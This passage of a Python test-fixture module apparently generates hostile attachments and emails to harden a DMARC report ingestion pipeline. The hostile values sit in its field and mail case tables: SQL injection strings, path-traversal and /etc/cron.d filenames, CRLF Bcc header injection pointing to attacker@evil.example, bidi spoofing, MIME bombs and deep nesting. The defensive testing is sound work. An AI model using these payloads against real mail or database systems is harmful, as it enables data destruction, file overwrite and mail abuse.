        must_reject=False,
        expect=(),
    ),
    _Field(
        "sqli_dkim_selector",
        "selector",
        "x'; DELETE FROM records; --",
        "SQL injection in a DKIM selector.",
        must_reject=False,
        expect=(),
    ),
    _Field(
        "sqli_reason_comment",
        "comment",
        "\"; UPDATE reports SET org_name='pwned'; --",
        "SQL injection in an override-reason comment.",
        must_reject=False,
        expect=(),
    ),
    _Field(
        "sqli_org_email",
        "email",
        "a@b.c'); DROP TABLE reports;--",
        "SQL injection in the reporter email.",
        must_reject=False,
        expect=(),
    ),
    _Field(
        "report_id_path_traversal",
        "report_id",
        "../../../../tmp/mockgen-pwned",
        "Path traversal in report_id (must never become a path).",
        must_reject=False,
        expect=(),
    ),
    _Field(
        "org_name_crlf_bcc_charref",
        "org_name",
        "Evil&#13;&#10;Bcc: attacker@evil.example&#13;&#10;Subject: pwned",
        "CR/LF + Bcc: via character references (survive XML newline normalisation).",
        must_reject=False,
        expect=(),
        forbidden=("\r", "\n"),
    ),
    _Field(
        "org_name_crlf_bcc_raw",
        "org_name",
        "Evil\r\nBcc: attacker@evil.example\r\n\r\nbody injection",
        "Raw CR/LF + Bcc: in org_name.",
        must_reject=False,
        expect=(),
        forbidden=("\r", "\n"),
    ),
    _Field(
        "org_email_crlf_bcc",
        "email",
        "a@b.example&#13;&#10;Bcc: attacker@evil.example",
        "CR/LF injection in the reporter email (would reach the digest's headers).",
        must_reject=False,
        expect=(),
        forbidden=("\r", "\n"),
    ),
    _Field(
        "report_id_crlf",
        "report_id",
        "id-1&#13;&#10;X-Injected: yes",
        "CR/LF in report_id.",
        must_reject=False,
        expect=(),
        forbidden=("\r", "\n"),
    ),
    _Field(
        "org_name_nul_raw",
        "org_name",
        b"Evil\x00Corp",
        "A raw NUL byte (illegal in XML 1.0).",
        expect=(R.XML_MALFORMED, R.INVALID_FIELD),
    ),
    _Field(
        "org_name_nul_charref",
        "org_name",
        "Evil&#0;Corp",
        "A &#0; character reference.",
        expect=(R.XML_MALFORMED, R.INVALID_FIELD),
    ),
    _Field(
        "org_name_control_chars",
        "org_name",
        "A\x7fB\x85C\u2028D\u2029E\tF",
        "DEL, C1, line/paragraph separators and a tab in org_name (legal XML).",
        must_reject=False,
        expect=(),
        forbidden=_CTRL,
    ),
    _Field(
        "org_name_bidi_override",
        "org_name",
        f"{_BIDI}evil.com\u202cgoogle.com",
        "Bidirectional override/"
        "isolate characters (visual spoofing in digests). Strict parsers strip them.",
        must_reject=False,
        expect=(),
        forbidden=tuple(_BIDI),
    ),
    _Field(
        "report_id_1000_chars",
        "report_id",
        "R" * 1000,
        "A 1000-character report_id.",
        must_reject=False,
        expect=(R.INVALID_FIELD,),
        max_len=255,
    ),
)


def _field_cases(limits: Limits) -> list[HostileCase]:
    out = []
    for f in _FIELDS:
        data = _sub(_VALID_XML, f.tag, f.value, f.nth)
        out.append(
            _case(
                f"field_{f.name}",
                data,
                "report.xml",
                "text/xml",
                set(f.expect),
                f.note,
                "field",
                must_reject=f.must_reject,
                forbidden_substrings=f.forbidden,
                max_text_length=f.max_len
                if f.max_len
                else (limits.max_text_length if not f.must_reject else None),
            )
        )
    # Giant free text, sized from the limits so the document just fits the attachment cap.
    n = limits.max_attachment_bytes - 8192
    blob = base64.b64encode(random.Random(5).randbytes(n * 3 // 4 + 3))[:n]
    out.append(
        _case(
            "field_org_name_10mb",
            _sub(_VALID_XML, "org_name", blob),
            "report.xml",
            "text/xml",
            {R.INVALID_FIELD, R.XML_LIMITS, R.TOO_LARGE},
            f"A {n:,}-character org_name (incompressible text, just under the attachment cap). "
            "Truncate to max_text_length or reject.",
            "field",
            must_reject=False,
            max_text_length=limits.max_text_length,
        )
    )
    return out


# --------------------------------------------------------------------------
# Public: attachments
# --------------------------------------------------------------------------


def hostile_attachments(limits: Limits | None = None) -> list[HostileCase]:
    """The whole hostile attachment corpus (builds in a few seconds, tens of MB at most)."""
    limits = limits or Limits()
    cases = [
        *_archive_cases(limits),
        *_xml_cases(limits),
        *_encoding_cases(),
        *_field_cases(limits),
    ]
    names = [c.name for c in cases]
    assert len(names) == len(set(names)), "duplicate hostile case names"
    return cases


# --------------------------------------------------------------------------
# Public: whole messages
# --------------------------------------------------------------------------


@dataclass(slots=True)
class HostileEmail:
    """A hostile message. ``expect_statuses`` are acceptable ``IngestStatus`` values; whatever
    the status, the pipeline must not crash, hang, write outside its data dir or blow memory."""

    name: str
    build: Callable[[], bytes]
    expect_statuses: frozenset[str]
    expect: frozenset[RejectCode]
    note: str
    large: bool = False  # bigger than max_message_bytes: generated lazily, tests may skip
    case: HostileCase | None = None
    forbidden_substrings: tuple[str, ...] = ()

    @property
    def data(self) -> bytes:
        return self.build()


_TO = "dmarc@example.com"


def _hdrs(subject: str, ctype: str, *, extra: list[tuple[str, str | bytes]] | None = None):
    return [
        ("From", "noreply-dmarc-support@google.com"),
        ("To", _TO),
        ("Subject", subject),
        ("Date", "Tue, 07 Jan 2025 02:11:05 +0000"),
        ("Message-ID", "<hostile.0001@google.com>"),
        ("MIME-Version", "1.0"),
        ("Content-Type", ctype),
        *(extra or []),
    ]


def _wrap(
    subject: str, filename: str, ctype: str, data: bytes, boundary: str = "BOUNDARY-1"
) -> bytes:
    body = mime.multipart(
        [
            mime.text_part("DMARC aggregate report attached."),
            mime.attachment(filename, ctype, data),
        ],
        boundary,
    )
    return mime.message(_hdrs(subject, f'multipart/mixed; boundary="{boundary}"'), body)


def _statuses_for(case: HostileCase) -> frozenset[str]:
    s = {"rejected"} if case.must_reject else {"rejected", "stored"}
    if case.expect & {R.UNSUPPORTED_TYPE, R.TOO_LARGE, R.NOT_DMARC}:
        s.add("not_dmarc")
    if R.TOO_LARGE in case.expect:
        s.add("oversized")
    return frozenset(s)


def _lazy(fn: Callable[..., bytes], *args: object) -> Callable[[], bytes]:
    return lambda: fn(*args)


def _mail_attacks(limits: Limits) -> list[HostileEmail]:
    out: list[HostileEmail] = []
    robust = frozenset({"not_dmarc", "rejected", "error"})
    maybe = frozenset({"stored", "not_dmarc", "rejected", "error"})
    zip_report = _zip_of("report.xml", _VALID_XML)

    def add(
        name: str,
        build: Callable[[], bytes],
        statuses: frozenset[str],
        note: str,
        *,
        expect: set[RejectCode] | None = None,
        large: bool = False,
        forbidden: tuple[str, ...] = (),
    ) -> None:
        out.append(
            HostileEmail(
                name,
                build,
                statuses,
                frozenset(expect or ()),
                note,
                large,
                forbidden_substrings=forbidden,
            )
        )

    def mime_bomb() -> bytes:
        parts = [mime.text_part("x") for _ in range(10_000)]
        return mime.message(
            _hdrs("many parts", 'multipart/mixed; boundary="B"'), mime.multipart(parts, "B")
        )

    add("mail_mime_bomb_10k_parts", mime_bomb, robust, "multipart/mixed with 10,000 tiny parts.")

    def mime_bomb_report() -> bytes:
        parts = [mime.text_part("x") for _ in range(10_000)]
        parts.append(mime.attachment("report.zip", "application/zip", zip_report))
        return mime.message(
            _hdrs("many parts then report", 'multipart/mixed; boundary="B"'),
            mime.multipart(parts, "B"),
        )

    add(
        "mail_mime_bomb_then_report",
        mime_bomb_report,
        maybe,
        "10,000 tiny parts followed by a valid report: processing or a clean refusal, no blow-up.",
    )

    def nested(depth: int) -> bytes:
        inner = mime.attachment("report.zip", "application/zip", zip_report)
        for i in range(depth - 1, -1, -1):
            b = f"nest{i}"
            inner = (
                mime.header_block([("Content-Type", f'multipart/mixed; boundary="{b}"')])
                + mime.CRLF
                + mime.multipart([inner], b)
            )
        head, _, body = inner.partition(mime.CRLF * 2)
        return (
            mime.header_block(_hdrs("nested", head.decode().split(": ", 1)[1])) + mime.CRLF + body
        )

    add(
        "mail_nested_multipart_500",
        _lazy(nested, 500),
        maybe,
        "500 nested multipart/mixed levels around a report.",
    )
    add(
        "mail_nested_multipart_5000",
        _lazy(nested, 5000),
        robust | {"stored"},
        "5,000 nested levels: beyond Python's recursion limit in naive parsers.",
    )

    def flood() -> bytes:
        n = limits.max_attachments_per_message * 10
        parts = [mime.text_part("many reports")]
        for i in range(n):
            xml = to_xml(
                dataclasses.replace(_REPORT, report_id=f"flood-{i}"), style="google", pretty=False
            )
            parts.append(mime.attachment(f"r{i}.zip", "application/zip", _zip_of(f"r{i}.xml", xml)))
        return mime.message(
            _hdrs("flood", 'multipart/mixed; boundary="F"'), mime.multipart(parts, "F")
        )

    add(
        "mail_attachment_flood",
        flood,
        maybe,
        f"{limits.max_attachments_per_message * 10} valid report zips in one message "
        "(max_attachments_per_message x 10): at most the cap may be processed.",
    )

    def huge() -> bytes:
        size = limits.max_message_bytes + 1024
        blob = random.Random(11).randbytes(size * 3 // 4)
        return _wrap("big", "big.bin", "application/octet-stream", blob)

    add(
        "mail_huge_message",
        huge,
        frozenset({"oversized", "rejected"}),
        f"A message larger than max_message_bytes ({limits.max_message_bytes + 1024:,} bytes); built lazily.",  # noqa: E501
        large=True,
    )

    def enc_word(s: str) -> str:
        return "=?utf-8?B?" + base64.b64encode(s.encode()).decode() + "?="

    add(
        "mail_subject_header_injection",
        _lazy(
            lambda: _wrap(
                enc_word(
                    "Report Domain: example.com\r\nBcc: attacker@evil.example\r\nX-Injected: yes"
                ),
                "report.zip",
                "application/zip",
                zip_report,
            ),
        ),
        frozenset({"stored", "rejected"}),
        "Subject is an encoded-word that decodes to CR/LF + Bcc:. Sanitise before logging or emailing.",  # noqa: E501
        forbidden=("\r", "\n"),
    )
    add(
        "mail_from_display_name_injection",
        _lazy(
            lambda: mime.message(
                [
                    (
                        "From",
                        f'"{enc_word("Google\r\nBcc: x@evil.example")}" <dmarc@receiver.example>',
                    ),
                    *_hdrs(
                        "Report Domain: example.com Submitter: x Report-ID: <1>",
                        'multipart/mixed; boundary="B"',
                    )[1:],
                ],
                mime.multipart(
                    [
                        mime.text_part("hi"),
                        mime.attachment("report.zip", "application/zip", zip_report),
                    ],
                    "B",
                ),
            )
        ),
        frozenset({"stored", "rejected"}),
        "From display name decodes to CR/LF + Bcc:.",
        forbidden=("\r", "\n"),
    )

    def odd_name(param_line: str) -> bytes:
        part = (
            mime.header_block(
                [
                    ("Content-Type", "application/zip"),
                    ("Content-Disposition", f"attachment; {param_line}"),
                    ("Content-Transfer-Encoding", "base64"),
                ]
            )
            + mime.CRLF
            + mime.b64_lines(zip_report)
        )
        return mime.message(
            _hdrs(
                "Report Domain: example.com Submitter: x Report-ID: <1>",
                'multipart/mixed; boundary="B"',
            ),
            mime.multipart([mime.text_part("hi"), part], "B"),
        )

    stored_or_not = frozenset({"stored", "rejected"})
    for label, line in (
        (
            "filename_crlf_encoded_word",
            'filename="' + enc_word("evil\r\nBcc: x@evil.example.zip") + '"',
        ),
        ("rfc2231_traversal", "filename*=utf-8''..%2F..%2F..%2Fetc%2Fpasswd.zip"),
        ("rfc2231_crlf", "filename*=utf-8''evil%0D%0ABcc%3A%20x%40evil.example.zip"),
        ("rfc2231_continuation_traversal", 'filename*0="../../../tmp/";filename*1="pwned.zip"'),
        ("plain_dotdot", 'filename="../../../tmp/mockgen-pwned.zip"'),
        ("plain_absolute", 'filename="/etc/cron.d/mockgen-pwned"'),
        ("windows_path", 'filename="C:\\\\Windows\\\\System32\\\\evil.zip"'),
        ("nul_in_name", "filename*=utf-8''evil%00.zip"),
        ("very_long", 'filename="' + "A" * 5000 + '.zip"'),
    ):
        add(
            f"mail_{label}",
            _lazy(odd_name, line),
            stored_or_not,
            f"Valid report zip with attachment parameter {line[:70]!r}. The filename is "
            "informational only: never used as a path, sanitised before logging.",
            forbidden=("\r", "\n", "\x00"),
        )

    def base64_garbage() -> bytes:
        part = (
            mime.header_block(
                [
                    ("Content-Type", "application/zip; name=report.zip"),
                    ("Content-Disposition", "attachment; filename=report.zip"),
                    ("Content-Transfer-Encoding", "base64"),
                ]
            )
            + mime.CRLF
            + b"!!!! this is @@@ not base64 ####\r\n"
            + base64.b64encode(random.Random(3).randbytes(300))[:-7]
            + b"\r\n"
        )
        return mime.message(
            _hdrs("garbage", 'multipart/mixed; boundary="B"'),
            mime.multipart([mime.text_part("x"), part], "B"),
        )

    add(
        "mail_base64_garbage",
        base64_garbage,
        robust,
        "Attachment body that is not valid base64.",
        expect={R.UNSUPPORTED_TYPE, R.BAD_ARCHIVE, R.XML_MALFORMED},
    )

    def b64_corrupt() -> bytes:
        enc = bytearray(mime.b64_lines(_zip_of("report.xml", _BIG_XML)))
        for i in range(200, len(enc) - 200, 997):
            if enc[i] not in b"\r\n":
                enc[i] = ord("!")
        part = (
            mime.header_block(
                [
                    ("Content-Type", "application/zip"),
                    ("Content-Disposition", "attachment; filename=report.zip"),
                    ("Content-Transfer-Encoding", "base64"),
                ]
            )
            + mime.CRLF
            + bytes(enc[:-3])
        )
        return mime.message(
            _hdrs("corrupt", 'multipart/mixed; boundary="B"'),
            mime.multipart([mime.text_part("x"), part], "B"),
        )

    add(
        "mail_base64_corrupt_zip",
        b64_corrupt,
        robust,
        "A real zip with invalid characters and bad padding in its base64.",
        expect={R.BAD_ARCHIVE, R.UNSUPPORTED_TYPE},
    )

    def truncated() -> bytes:
        full = _wrap(
            "Report Domain: example.com Submitter: x Report-ID: <1>",
            "report.zip",
            "application/zip",
            _zip_of("report.xml", _BIG_XML),
        )
        return full[: len(full) * 7 // 10]

    add(
        "mail_truncated_mime",
        truncated,
        robust,
        "A report email cut off 70% of the way in (no closing boundary).",
        expect={R.BAD_ARCHIVE, R.UNSUPPORTED_TYPE},
    )

    def junk_headers() -> bytes:
        hdr: list[tuple[str, str | bytes]] = [
            ("From", b"\xe9\xe8\xff <dmarc@receiver.example>"),
            ("To", _TO),
            ("Subject", b"\xff\xfe\x80 Report Domain: example.com \x01\x02"),
            ("X-Junk", b"\x00\x01\x02 \x80\x81"),
            ("Date", "not a date"),
            ("Message-ID", b"<\xff\xfe@x>"),
            ("MIME-Version", "1.0"),
            ("Content-Type", 'multipart/mixed; boundary="B"'),
        ]
        part = (
            mime.header_block(
                [
                    ("Content-Type", b'application/zip; name="\xe9\xe8.zip"'),
                    ("Content-Disposition", b'attachment; filename="\xe9\xe8.zip"'),
                    ("Content-Transfer-Encoding", "base64"),
                ]
            )
            + mime.CRLF
            + mime.b64_lines(zip_report)
        )
        return mime.message(hdr, mime.multipart([mime.text_part("x"), part], "B"))

    add(
        "mail_8bit_junk_headers",
        junk_headers,
        maybe,
        "Raw 8-bit and control bytes in From/Subject/Message-ID/filename.",
        forbidden=("\x00", "\x01", "\x02"),
    )

    body_b64 = mime.b64_lines(zip_report)
    add(
        "mail_missing_boundary_param",
        _lazy(
            lambda: mime.message(
                _hdrs("no boundary", "multipart/mixed"), b"--B\r\n\r\nhello\r\n--B--\r\n"
            )
        ),
        robust,
        "multipart/mixed with no boundary parameter.",
    )
    add(
        "mail_boundary_absent_from_body",
        _lazy(
            lambda: mime.message(
                _hdrs("boundary absent", 'multipart/mixed; boundary="NOPE"'), body_b64
            )
        ),
        robust,
        "A boundary is declared but never appears in the body.",
    )
    add(
        "mail_empty_boundary",
        _lazy(
            lambda: mime.message(
                _hdrs("empty boundary", 'multipart/mixed; boundary=""'), b"--\r\nhello\r\n----\r\n"
            )
        ),
        robust,
        "An empty boundary string.",
    )
    add("mail_empty_message", _lazy(lambda: b""), robust, "A zero-byte message.")
    add(
        "mail_binary_garbage",
        _lazy(lambda: random.Random(21).randbytes(65536)),
        robust,
        "64 kB of random bytes.",
    )
    add(
        "mail_header_flood_20k",
        _lazy(
            lambda: mime.message(
                [("From", "a@b.example"), *[("X-Junk", f"{i}" * 8) for i in range(20_000)]],
                b"body\r\n",
            )
        ),
        robust,
        "20,000 header lines.",
    )
    add(
        "mail_long_header_line",
        _lazy(
            lambda: mime.message([("From", "a@b.example"), ("Subject", "S" * 1_000_000)], b"x\r\n")
        ),
        robust,
        "A single 1 MB Subject header.",
    )
    return out


def hostile_emails(limits: Limits | None = None) -> list[HostileEmail]:
    """Each hostile attachment as a normal-looking report email, plus mail-level attacks."""
    limits = limits or Limits()
    out: list[HostileEmail] = []
    for case in hostile_attachments(limits):
        subject = f"Report Domain: example.com Submitter: google.com Report-ID: <{case.name}>"
        out.append(
            HostileEmail(
                name=f"attach_{case.name}",
                build=_lazy(_wrap, subject, case.filename, case.content_type, case.data),
                expect_statuses=_statuses_for(case),
                expect=case.expect,
                note=case.note,
                case=case,
                forbidden_substrings=case.forbidden_substrings,
            )
        )
    out.extend(_mail_attacks(limits))
    return out
